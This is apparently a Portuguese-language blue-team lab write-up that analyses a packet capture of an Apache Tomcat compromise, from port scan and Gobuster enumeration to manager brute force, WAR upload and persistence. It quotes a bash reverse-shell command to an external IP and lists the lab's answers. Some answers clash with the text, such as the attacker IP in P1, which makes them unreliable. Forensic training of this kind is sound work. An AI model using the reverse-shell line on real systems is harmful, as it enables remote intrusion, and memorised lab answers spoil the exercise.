[ Relatório de Análise de Incidente ] Comprometimento de Servidor Apache Tomcat via Análise de Rede Blue Team Lab - Cyber Defender

De: Fellipe Marques Sales

Descrição : Esse relatório documenta a investigacao técnica do incidente que culminou no comprometimento de um servidor web Apache Tomcat hospedado na intranet corporativa. O mapeamento abrange desde a varredura perimetral inicial e enumeracao de diretorios até a execucao do ataque de forca bruta contra a interface administrativa

# P1.  
### arquivo pcap capturado revela inúmeras solicitações em diferentes portas, sugerindo que o invasor pode ter verificado o servidor em busca de vulnerabilidades. Você consegue identificar o endereço IP da fonte responsável por iniciar essas solicitações?

Para isso precisamos ir ao Wireshark é navegar até o menu estatísticas > Endpoints e selecionar a Aba TCP. Para que possamos analisar qualquer tráfego anômalo 
<img width="1915" height="940" alt="image" src="https://github.com/user-attachments/assets/ee67bb50-2d51-4adf-a101-1ee415ebbc28" />
Como podemos ver, o endereço IP 10.0.0.112 faz várias requisições para portas diferentes, esse comportamento é suspeito e pode indicar uma tentativa de varredura de porta ou reconhecimento pelo endereço IP

Resposta : "14.0.0.120"

# P2.
### Com base no endereço IP do invasor, você pode determinar a localização geográfica, especificamente a cidade, de onde o ataque se originou?

Para determinar a localização do atacante precisamos utilizar uma ferramenta online "Whats is my ip location" e realizar a pesquisa do IP atacante. para determinar sua  localização  
<img width="1920" height="871" alt="image" src="https://github.com/user-attachments/assets/d40b46a1-3416-4b71-8c4d-cfe3115444bb" />
Como podemos ver o ataque se originou na china na cidade de Guangzhou

Resposta : "China, Guangzhou" 

# P3.
### Entre as várias portas abertas detectadas durante a verificação, uma fornece acesso ao painel administrativo do servidor web. Qual número de porta corresponde ao painel de administração?

Ao realizara análise dos pacotes podemos notar um alto volume de respostas de (Flags) TCP RST, ACK enviadas pelo servidor vítima. Esse comportamento confirma o recebimento de requisições SYN em portas fechadas, gerando recusas imediatas por parte do sistema operacional do servidor, o que caracteriza um PORT SCAN automatizado. Usaremos o filtro ip.addr == 14.0.0.120 && http
<img width="1920" height="618" alt="image" src="https://github.com/user-attachments/assets/8d1603be-d4f8-4df9-a863-c6ce61645d9c" />
Como podemos analisar o atacante identificou e utilizou a porta TCP 8080 em estado aberto, O exame dos fluxos subsequentes revela que essa porta hospedava o serviço HTTP do apache Tomcat. 

Resposta : "Porta TCP 8080" 

p

# P4.
###  O invasor usou certas ferramentas para enumerar arquivos e diretórios no servidor web comprometido. Que ferramenta(s) você pode identificar a partir da análise que o invasor usou para esse processo de enumeração?

Ao rolarmos para baixo, podemos ver que existe várias solicitações que possuem resposta do servidor 404, que significa um ataque de forca bruta. Ao seguirmos o fluxo htpp de qualquer dessas requisições podemos identificar a ferramenta que o invasor está usando para realizar o ataque de forca bruta 
<img width="1879" height="1006" alt="image" src="https://github.com/user-attachments/assets/13ffce9f-0705-406d-a1f8-0a1fe1b82e90" />

Resposta : "Gobuster 3.6" 

# P5
### Durante o processo de enumeração, o invasor conseguiu localizar o diretório associado à interface administrativa. Qual é o nome deste diretório?

Logo após o ataque de forca bruta, podemos notar no fluxo de requisições a resposta 200 servidor, que indica que o ataque foi bem sucedido. Ao examinar o fluxo podemos ver o diretório que o invasor tem acesso. 
<img width="1701" height="195" alt="image" src="https://github.com/user-attachments/assets/e04c788a-56e1-413b-aa60-50499c6f51ec" />

Resposta : "/manager" 

# P6 
### Depois de encontrar o painel de administração, o invasor tentou um ataque de força bruta para obter acesso. Que combinação de nome de usuário e código de passagem eles usaram com sucesso?

Vamos usar uma ferramenta chamada Network mine para que possamos analisar as tentativas de login transmitidas pelo tráfego http
<img width="1920" height="809" alt="image" src="https://github.com/user-attachments/assets/dbce9349-a1a2-41ac-b695-e1eb1308aef8" />
Na seção Credenciais podemos ver claramente o usuário e a senha 

Resposta : "Admin:Tomcat" 

# P7 
### Uma vez autenticado, o invasor carregou um arquivo malicioso com a intenção de criar um shell reverso. Qual é o nome do arquivo carregado?

Para identificar qual foi o arquivo depositado precisamos analisar as requisições HTTTP POST 
<img width="1531" height="839" alt="image" src="https://github.com/user-attachments/assets/e5c9cda9-40bf-4b35-8881-25c5133d10c6" />
Podemos ver analisando mais a fundo o nome exato do arquivo 

Resposta : "JXQOZY.war" 

# P8 
### Para manter a persistência no servidor comprometido, o invasor agendou um comando para garantir que pudesse se reconectar mais tarde. Qual é o comando exato que eles usaram?

Buscando estabilizar a conexao e garantir o acesso continuo independentemente da sessao http, o atacante exuta um comande para estabelecer um reverse shell de volta para sua infraestrutura de controle na porta TCP 443, usaremos o filtro tcp.flags == 0x012 
<img width="1373" height="508" alt="image" src="https://github.com/user-attachments/assets/ab0738df-9a85-46f6-af7a-5a14802ce11e" />
Como podemos ver a execução desse comando redirecionou a entrada e saída do interpretador de comandos interativos bash para a porta 443 do ip externo 14.0.0.120 comando exato extraído do fluxo de tráfego TCP /bin/bash -c 'bash -i >& /dev/tcp/14.0.0.120/443 0>&1'

resposta : "14.0.0.120:443" 


Recomendações Estratégicas de Segurança: 
1 - Contenção e Erradicação Imediatas 
2 - Endurecimento de Aplicação e Servidor (Hardening)
3 - Monitoramento e Detecção de Tráfego

ass : Fellipe Marques Sales 



















